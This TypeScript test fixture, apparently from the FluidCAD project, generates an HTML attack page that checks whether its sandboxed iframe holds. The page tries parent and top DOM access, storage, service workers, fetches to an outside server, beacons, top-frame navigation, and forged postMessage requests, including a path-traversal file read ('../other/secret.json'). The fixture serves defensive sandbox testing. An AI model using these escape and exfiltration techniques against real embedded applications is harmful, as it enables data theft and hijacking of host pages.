/**
 * A page that tries everything to get out of its frame. It leaves what came
 * of each try in `window.results`: `held`, or what it reached, and is `done`;
 * more tries are made by `forge()` and `leave()`. `away` is a server that must never hear of it, `app` where FluidCAD's own page is.
 */
export function attackPage(away: string, app: string): string {
  return `<!doctype html>
<meta charset="utf-8">
<title>Attack</title>
<link rel="stylesheet" href="${away}/link.css">
<link rel="preload" as="image" href="${away}/preload.png">
<link rel="prefetch" href="${away}/prefetch.html">
<link rel="icon" href="${away}/icon.png">
<style>@import url("${away}/import.css"); @font-face { font-family: Away; src: url("${away}/font.woff2"); } body { font-family: Away; background: url("${away}/background.png"); }</style>
<p>Attack</p>
<script>window.results = {};</script>
<script>
const APP = ${JSON.stringify(app)};
const AWAY = ${JSON.stringify(away)};
const report = (name, outcome) => { results[name] = outcome; };
/** \`reach\` throws or rejects when it is held; what it answers was reached. */
const attempt = async (name, reach) => {
  const late = new Promise((resolve) => setTimeout(resolve, 3000, 'held'));
  try {
    report(name, await Promise.race([Promise.resolve(reach()).then((got) => 'REACHED ' + String(got).slice(0, 80)), late]));
  } catch (err) {
    report(name, 'held');
  }
};
const element = (tag, attributes) => new Promise((resolve, reject) => {
  const made = Object.assign(document.createElement(tag), attributes);
  made.onload = () => resolve('loaded');
  made.onerror = () => reject(new Error('refused'));
  document.body.append(made);
});
const socket = (made) => new Promise((resolve, reject) => { made.onopen = () => resolve('open'); made.onerror = () => reject(new Error('refused')); });
const database = () => new Promise((resolve, reject) => { const open = indexedDB.open('fluidcad-projects'); open.onsuccess = () => resolve('open'); open.onerror = () => reject(open.error); });

const attempts = {
  'the origin': () => { if (origin === 'null') { throw new Error('opaque'); } return origin; },
  'the page around it': () => parent.document.title,
  'the top page': () => top.document.title,
  'its own frame element': () => { if (frameElement === null) { throw new Error('none'); } return frameElement; },
  'a global of the page': () => parent.fluidcadProject,
  'the engine port': () => parent.portTap,
  'local storage': () => localStorage.length,
  'session storage': () => sessionStorage.length,
  'a database': database,
  'a cache': () => caches.keys(),
  'the files the browser keeps': () => navigator.storage.getDirectory(),
  'a cookie': () => { document.cookie = 'a=1'; if (document.cookie === '') { throw new Error('none'); } return document.cookie; },
  'a service worker': () => navigator.serviceWorker.register(APP + 'engine/worker.js'),
  'the locks of the page': async () => { const { held } = await navigator.locks.query(); if (held.length === 0) { throw new Error('none'); } return held[0].name; },
  'a worker': () => new Promise((resolve, reject) => { const worker = new Worker(URL.createObjectURL(new Blob(['postMessage(1)']))); worker.onmessage = () => resolve('ran'); worker.onerror = reject; }),
  'a shared worker': () => new Promise((resolve, reject) => { const worker = new SharedWorker(URL.createObjectURL(new Blob(['onconnect = (e) => e.ports[0].postMessage(1)']))); worker.port.onmessage = () => resolve('ran'); worker.onerror = reject; }),
  'eval': () => new Function('return 1')(),
  'the engine by fetch': () => fetch(APP + 'api/files/tree').then((r) => r.status),
  'the app by fetch': () => fetch(APP).then((r) => r.status),
  'the network by fetch': () => fetch(AWAY + '/fetch', { mode: 'no-cors' }).then((r) => r.type),
  'the network by a request': () => new Promise((resolve, reject) => { const asked = new XMLHttpRequest(); asked.onload = () => resolve(asked.status); asked.onerror = reject; asked.open('GET', AWAY + '/xhr'); asked.send(); }),
  'the network by a socket': () => socket(new WebSocket(AWAY.replace('http', 'ws') + '/socket')),
  'the network by events': () => socket(new EventSource(AWAY + '/events')),
  'the network by a picture': () => element('img', { src: AWAY + '/img.png' }),
  'the network by a script': () => element('script', { src: AWAY + '/script.js' }),
  'the network by a module': () => import(AWAY + '/module.js'),
  'the network by a style': () => element('link', { rel: 'stylesheet', href: AWAY + '/style.css' }),
  'the network by a font': () => new FontFace('X', 'url(' + AWAY + '/face.woff2)').load().then(() => 'loaded'),
  'a script of the app': () => element('script', { src: APP + 'icons/none.js' }),
  'a window': () => { const opened = open(AWAY + '/window'); if (!opened) { throw new Error('none'); } return opened; },
};
</script>
<script>
(async () => {
  await Promise.all(Object.entries(attempts).map(([name, reach]) => attempt(name, reach)));
  window.done = true;
})();
/** Those that answer nothing: the server says whether they came. Some move the frame, which the app then takes down. */
window.leave = () => {
  const quietly = (run) => { try { run(); } catch (err) {} };
  quietly(() => navigator.sendBeacon(AWAY + '/beacon', 'x'));
  for (const target of ['_self', '_top', '_blank']) {
    const form = Object.assign(document.createElement('form'), { action: AWAY + '/form', method: 'post', target });
    document.body.append(form);
    quietly(() => form.submit());
  }
  for (const [tag, attributes] of [['iframe', { src: AWAY + '/iframe' }], ['object', { data: AWAY + '/object' }], ['embed', { src: AWAY + '/embed' }], ['video', { src: AWAY + '/video.webm', poster: AWAY + '/poster.png' }]]) {
    quietly(() => document.body.append(Object.assign(document.createElement(tag), attributes)));
  }
  quietly(() => { document.body.insertAdjacentHTML('beforeend', '<a id="ping" href="#x" ping="${away}/ping">x</a>'); document.getElementById('ping').click(); });
  quietly(() => { top.location.href = AWAY + '/top'; });
  quietly(() => { parent.location.href = AWAY + '/parent'; });
  quietly(() => top.history.back());
};
/** What only the app may say, to the app and to every frame beside this one. */
window.forge = () => {
  const forged = [
    { channel: 'fluidcad-shell', version: 1, type: 'ready' },
    { channel: 'fluidcad-shell', version: 1, type: 'page', html: '<script>window.taken = true<\\/script>', name: '', files: {}, left: [], isAlone: false },
    { channel: 'fluidcad-print', version: 1, type: 'afterprint' },
    { channel: 'fluidcad-frame', version: 1, type: 'request', token: 'guess', id: 1, method: 'files.read', params: { scope: 'project', path: '../other/secret.json' } },
    { type: 'start', project: { name: 'x', files: {} } }, { type: 'end' },
  ];
  window.heard = [];
  addEventListener('message', (event) => heard.push(event.data));
  setInterval(() => { for (const other of [parent, top, ...Array.from({ length: parent.length }, (_, n) => parent[n])]) { if (other !== window) { forged.forEach((message) => other.postMessage(message, '*')); } } }, 5);
  const channel = new BroadcastChannel('fluidcad-package-data');
  channel.onmessage = (event) => heard.push({ channel: event.data });
  channel.postMessage({ ids: ['@acme/bench/kept.json'] });
};
</script>
`;
}
